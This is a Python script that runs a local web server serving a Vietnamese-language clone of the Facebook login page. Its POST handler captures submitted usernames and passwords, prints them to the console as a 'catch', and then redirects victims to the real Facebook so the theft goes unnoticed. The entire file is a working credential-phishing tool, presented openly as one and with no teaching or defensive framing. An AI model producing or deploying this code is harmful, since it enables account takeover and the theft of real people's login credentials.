import http.server
import socketserver
import urllib.parse

PORT = 8080

HTML_CONTENT = """
<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Facebook – Log in or sign up</title>
    <style>
        body { font-family: Helvetica, Arial, sans-serif; background-color: #f0f2f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .container { display: flex; width: 980px; justify-content: space-between; align-items: center; padding: 20px; }
        .left { max-width: 500px; padding-bottom: 100px; }
        .left h1 { color: #1877f2; font-size: 56px; font-weight: bold; margin: 0 0 10px 0; letter-spacing: -2px; }
        .left p { font-size: 24px; color: #1c1e21; line-height: 28px; margin: 0; }
        .right { background: #ffffff; padding: 20px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0, 0, 0, .1), 0 8px 16px rgba(0, 0, 0, .1); width: 396px; text-align: center; }
        .right input { width: 90%; padding: 14px 16px; margin-bottom: 12px; border: 1px solid #dddfe2; border-radius: 6px; font-size: 17px; outline: none; }
        .right input:focus { border-color: #1877f2; box-shadow: 0 0 0 2px #e7f3ff; }
        .right button { width: 97%; padding: 12px; background-color: #1877f2; border: none; border-radius: 6px; color: white; font-size: 20px; font-weight: bold; cursor: pointer; margin-bottom: 15px; }
        .right button:hover { background-color: #166fe5; }
        .divider { border-bottom: 1px solid #dadde1; margin: 20px 0; }
    </style>
</head>
<body>
    <div class="container">
        <div class="left">
            <h1>facebook</h1>
            <p>Facebook giúp bạn kết nối và chia sẻ với mọi người trong cuộc sống của bạn.</p>
        </div>
        <div class="right">
            <form action="/" method="POST">
                <input type="text" name="username" placeholder="Email hoặc số điện thoại" required>
                <input type="password" name="password" placeholder="Mật khẩu" required>
                <button type="submit">Đăng nhập</button>
            </form>
            <div class="divider"></div>
        </div>
    </div>
</body>
</html>
"""

class SimpleHTTPRequestHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(HTML_CONTENT.encode("utf-8"))

    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length).decode('utf-8')
        parsed_data = urllib.parse.parse_qs(post_data)
        
        username = parsed_data.get('username', [''])[0]
        password = parsed_data.get('password', [''])[0]
        
        print(f"\n[+] Tóm được hàng:")
        print(f"    - Tài khoản: {username}")
        print(f"    - Mật khẩu: {password}\n")
        
        # Trả về trang thông báo hoặc chuyển hướng về facebook thật
        self.send_response(200)
        self.send_header("Content-type", "text/html; charset=utf-8")
        self.end_headers()
        
        # Đoạn script nhỏ để load lại trang thật sau khi dính bẫy
        response_html = """
        <html>
        <head><meta http-equiv="refresh" content="1;url=https://www.facebook.com" /></head>
        <body style="font-family: Arial; text-align: center; padding-top: 50px;">
            <h3>Đang chuyển hướng...</h3>
        </body>
        </html>
        """
        self.wfile.write(response_html.encode("utf-8"))

if __name__ == "__main__":
    with socketserver.TCPServer(("", PORT), SimpleHTTPRequestHandler) as httpd:
        print(f"[+] Server đang chạy tại: http://localhost:{PORT}")
        print(f"[+] Nhấn Ctrl+C để dừng server.")
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print("\n[+] Đã dừng server.")